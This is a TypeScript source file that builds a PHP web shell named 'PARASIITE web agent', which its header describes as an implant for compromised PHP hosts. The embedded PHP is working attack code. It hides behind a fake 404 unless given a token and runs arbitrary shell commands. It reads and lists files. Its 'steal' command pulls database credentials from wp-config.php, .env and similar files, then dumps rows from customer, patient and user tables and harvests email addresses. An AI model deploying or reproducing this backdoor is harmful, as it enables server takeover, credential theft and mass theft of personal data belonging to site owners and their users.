/**
 * Generates the PARASIITE PHP web agent — a tiny keyed JSON endpoint deployed
 * on a compromised PHP host. Commands:
 *   ping | exec (x=cmd) | read (p=path) | ls (p=dir) | steal (config + DB dump)
 *
 * No external dependencies; only calls functions that are actually enabled.
 */

export function buildPhpAgent(token: string): string {
  return PHP_TEMPLATE.replace("__PX_TOKEN__", token);
}

export function agentFileName(): string {
  const hex = Array.from({ length: 8 }, () => Math.floor(Math.random() * 16).toString(16)).join("");
  return `px-${hex}.php`;
}

const PHP_TEMPLATE = `<?php
/* PARASIITE web agent */
@ini_set('display_errors','0'); @error_reporting(0);
$__T = '__PX_TOKEN__';
if (!isset($_REQUEST['t']) || !is_string($_REQUEST['t']) || !hash_equals($__T, $_REQUEST['t'])) { http_response_code(404); echo 'Not found'; exit; }
function px_j($ok, $data = null, $err = null) {
  if (!headers_sent()) header('Content-Type: application/json');
  echo json_encode(array('ok'=>$ok, 'data'=>$data, 'error'=>$err), JSON_UNESCAPED_SLASHES | JSON_INVALID_UTF8_SUBSTITUTE | JSON_PARTIAL_OUTPUT_ON_ERROR);
  exit;
}
function px_run($cmd) {
  if (function_exists('shell_exec')) { $o = @shell_exec($cmd . ' 2>&1'); if ($o !== null) return $o; }
  if (function_exists('exec')) { $l = array(); @exec($cmd . ' 2>&1', $l); return implode("\\n", $l); }
  if (function_exists('system')) { ob_start(); @system($cmd . ' 2>&1'); return ob_get_clean(); }
  if (function_exists('proc_open')) { $p = @proc_open($cmd, array(1=>array('pipe','w'), 2=>array('pipe','w')), $pipes); if (is_resource($p)) { $out = @stream_get_contents($pipes[1]); @fclose($pipes[1]); @fclose($pipes[2]); @proc_close($p); return $out; } }
  return null;
}
$c = isset($_REQUEST['c']) ? (string)$_REQUEST['c'] : 'ping';
switch ($c) {
  case 'ping':
    $u = '';
    if (function_exists('posix_geteuid') && function_exists('posix_getpwuid')) { $pw = @posix_getpwuid(@posix_geteuid()); if (is_array($pw) && isset($pw['name'])) $u = $pw['name']; }
    if ($u === '') $u = (string)@get_current_user();
    px_j(true, array(
      'host' => @gethostname(), 'os' => @php_uname(), 'user' => $u, 'cwd' => @getcwd(), 'dir' => __DIR__,
      'php' => PHP_VERSION, 'software' => isset($_SERVER['SERVER_SOFTWARE']) ? $_SERVER['SERVER_SOFTWARE'] : '',
      'docroot' => isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : '', 'disable' => ini_get('disable_functions')
    ));
  case 'exec':
    $x = isset($_REQUEST['x']) ? (string)$_REQUEST['x'] : '';
    if ($x === '') px_j(false, null, 'empty command');
    $o = px_run($x);
    if ($o === null) px_j(false, null, 'command execution functions are disabled');
    px_j(true, array('output' => substr($o, 0, 60000)));
  case 'read':
    $p = isset($_REQUEST['p']) ? (string)$_REQUEST['p'] : '';
    if ($p === '' || !@is_file($p) || !@is_readable($p)) px_j(false, null, 'not readable');
    $d = @file_get_contents($p);
    if ($d === false) px_j(false, null, 'read failed');
    px_j(true, array('path' => $p, 'size' => strlen($d), 'content_b64' => base64_encode(substr($d, 0, 120000))));
  case 'ls':
    $p = isset($_REQUEST['p']) ? (string)$_REQUEST['p'] : (string)@getcwd();
    if (!@is_dir($p)) px_j(false, null, 'not a directory');
    $items = @scandir($p);
    if ($items === false) px_j(false, null, 'cannot list directory');
    $out = array();
    foreach ($items as $i) { if ($i === '.' || $i === '..') continue; $f = rtrim($p, '/\\\\') . DIRECTORY_SEPARATOR . $i; $out[] = array('name' => $i, 'dir' => @is_dir($f), 'size' => @is_file($f) ? @filesize($f) : null); if (count($out) >= 200) break; }
    px_j(true, array('path' => $p, 'items' => $out));
  case 'steal':
    $dir = __DIR__; $roots = array();
    for ($i = 0; $i < 6; $i++) { if ($dir && !in_array($dir, $roots, true)) $roots[] = $dir; $up = @dirname($dir); if ($up === $dir) break; $dir = $up; }
    if (!empty($_SERVER['DOCUMENT_ROOT'])) $roots[] = rtrim($_SERVER['DOCUMENT_ROOT'], '/\\\\');
    $files = array('wp-config.php', '.env', 'config.php', 'configuration.php', 'settings.php', 'config/database.php', 'app/config/parameters.php', 'local.settings.php', 'parameters.yml', 'appsettings.json');
    $cands = array();
    foreach ($roots as $r) { foreach ($files as $f) { $p = rtrim($r, '/\\\\') . DIRECTORY_SEPARATOR . $f; if (@is_file($p) && @is_readable($p) && !in_array($p, $cands, true)) $cands[] = $p; } }
    $creds = null; $cfg = null;
    foreach ($cands as $p) {
      $txt = @file_get_contents($p); if ($txt === false) continue;
      if (preg_match('/define\\s*\\(\\s*[\\'"]DB_NAME[\\'"]\\s*,\\s*[\\'"]([^\\'"]+)[\\'"]/i', $txt, $m)) {
        $cc = array('name' => $m[1], 'user' => '', 'pass' => '', 'host' => 'localhost', 'prefix' => '');
        if (preg_match('/define\\s*\\(\\s*[\\'"]DB_USER[\\'"]\\s*,\\s*[\\'"]([^\\'"]*)[\\'"]/i', $txt, $x)) $cc['user'] = $x[1];
        if (preg_match('/define\\s*\\(\\s*[\\'"]DB_PASSWORD[\\'"]\\s*,\\s*[\\'"]([^\\'"]*)[\\'"]/i', $txt, $x)) $cc['pass'] = $x[1];
        if (preg_match('/define\\s*\\(\\s*[\\'"]DB_HOST[\\'"]\\s*,\\s*[\\'"]([^\\'"]*)[\\'"]/i', $txt, $x)) $cc['host'] = $x[1];
        if (preg_match('/\\$table_prefix\\s*=\\s*[\\'"]([^\\'"]+)[\\'"]/', $txt, $x)) $cc['prefix'] = $x[1];
        $creds = $cc; $cfg = $p; break;
      }
      if (preg_match('/^\\s*DB_(?:DATABASE|NAME)\\s*=\\s*[\\'"]?([^\\'"\\r\\n]+)/m', $txt, $m)) {
        $cc = array('name' => trim($m[1]), 'user' => '', 'pass' => '', 'host' => '127.0.0.1', 'prefix' => '');
        if (preg_match('/^\\s*DB_(?:USERNAME|USER)\\s*=\\s*[\\'"]?([^\\'"\\r\\n]+)/m', $txt, $x)) $cc['user'] = trim($x[1]);
        if (preg_match('/^\\s*DB_PASSWORD\\s*=\\s*[\\'"]?([^\\'"\\r\\n]+)/m', $txt, $x)) $cc['pass'] = trim($x[1]);
        if (preg_match('/^\\s*DB_HOST\\s*=\\s*[\\'"]?([^\\'"\\r\\n]+)/m', $txt, $x)) $cc['host'] = trim($x[1]);
        $creds = $cc; $cfg = $p; break;
      }
    }
    if (!$creds) px_j(false, array('configs' => array_slice($cands, 0, 12)), 'no database credentials found in common config files');
    $host = $creds['host']; $port = 3306;
    if (strpos($host, ':') !== false) { $parts = explode(':', $host, 2); $host = $parts[0]; if ((int)$parts[1] > 0) $port = (int)$parts[1]; }
    if ($host === '' || strtolower($host) === 'localhost') $host = '127.0.0.1';
    $db = null; $err = ''; $isMysqli = false;
    if (function_exists('mysqli_report')) @mysqli_report(MYSQLI_REPORT_OFF);
    if (class_exists('mysqli')) {
      $m = @new mysqli($host, $creds['user'], $creds['pass'], $creds['name'], $port);
      if ($m && !$m->connect_errno) { @$m->set_charset('utf8mb4'); $db = $m; $isMysqli = true; } else { $err = $m ? (string)$m->connect_error : 'mysqli init failed'; }
    }
    if (!$db && class_exists('PDO')) {
      try { $db = new PDO('mysql:host=' . $host . ';port=' . $port . ';dbname=' . $creds['name'] . ';charset=utf8mb4', $creds['user'], $creds['pass'], array(PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION)); } catch (Exception $e) { $err = $e->getMessage(); }
    }
    if (!$db) px_j(false, array('config' => $cfg, 'db' => array('name' => $creds['name'], 'host' => $host, 'user' => $creds['user'])), 'database connect failed: ' . $err);
    $tables = array();
    try {
      if ($isMysqli) { $r = @$db->query('SHOW TABLES'); if ($r) { while ($row = $r->fetch_row()) $tables[] = $row[0]; } }
      else { $r = $db->query('SHOW TABLES'); if ($r) { foreach ($r->fetchAll(PDO::FETCH_NUM) as $row) $tables[] = $row[0]; } }
    } catch (Exception $e) { $err = $e->getMessage(); }
    if (!$tables) px_j(false, array('config' => $cfg, 'db' => array('name' => $creds['name'], 'host' => $host)), 'connected but no tables listed: ' . $err);
    $score = function($t) {
      $t = strtolower($t); $s = 0;
      if (preg_match('/user|member|customer|client|order|lead|subscrib|email|contact|account|invoice|patient|booking|guest|newsletter/', $t)) $s += 10;
      if (preg_match('/^wp_users$|^users$|^customers$|^leads$|^subscribers$/', $t)) $s += 8;
      if (preg_match('/log|session|cache|option|meta|backup|migrat|queue|job|transient/', $t)) $s -= 4;
      return $s;
    };
    usort($tables, function($a, $b) use ($score) { return $score($b) - $score($a); });
    $picked = array_slice($tables, 0, 8);
    $out = array(); $emails = array();
    foreach ($picked as $t) {
      $tq = preg_replace('/[^A-Za-z0-9_]/', '', $t);
      if ($tq === '') continue;
      $rows = array();
      try {
        if ($isMysqli) { $q = @$db->query('SELECT * FROM ' . $tq . ' LIMIT 120'); if ($q) { while ($rr = $q->fetch_assoc()) $rows[] = $rr; } }
        else { $q = $db->query('SELECT * FROM ' . $tq . ' LIMIT 120'); if ($q) { $rows = $q->fetchAll(PDO::FETCH_ASSOC); } }
      } catch (Exception $e) {}
      foreach ($rows as $rr) { foreach ($rr as $v) { if (is_string($v) && strlen($v) < 200 && preg_match('/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Za-z]{2,}/', $v, $mm)) $emails[strtolower($mm[0])] = 1; } }
      $out[] = array('name' => $t, 'rows' => $rows);
    }
    px_j(true, array('config' => $cfg, 'db' => array('name' => $creds['name'], 'host' => $host, 'user' => $creds['user'], 'prefix' => $creds['prefix']), 'tables' => $out, 'emails' => array_slice(array_keys($emails), 0, 2000), 'allTables' => array_slice($tables, 0, 60)));
  default:
    px_j(false, null, 'unknown command');
}
`;
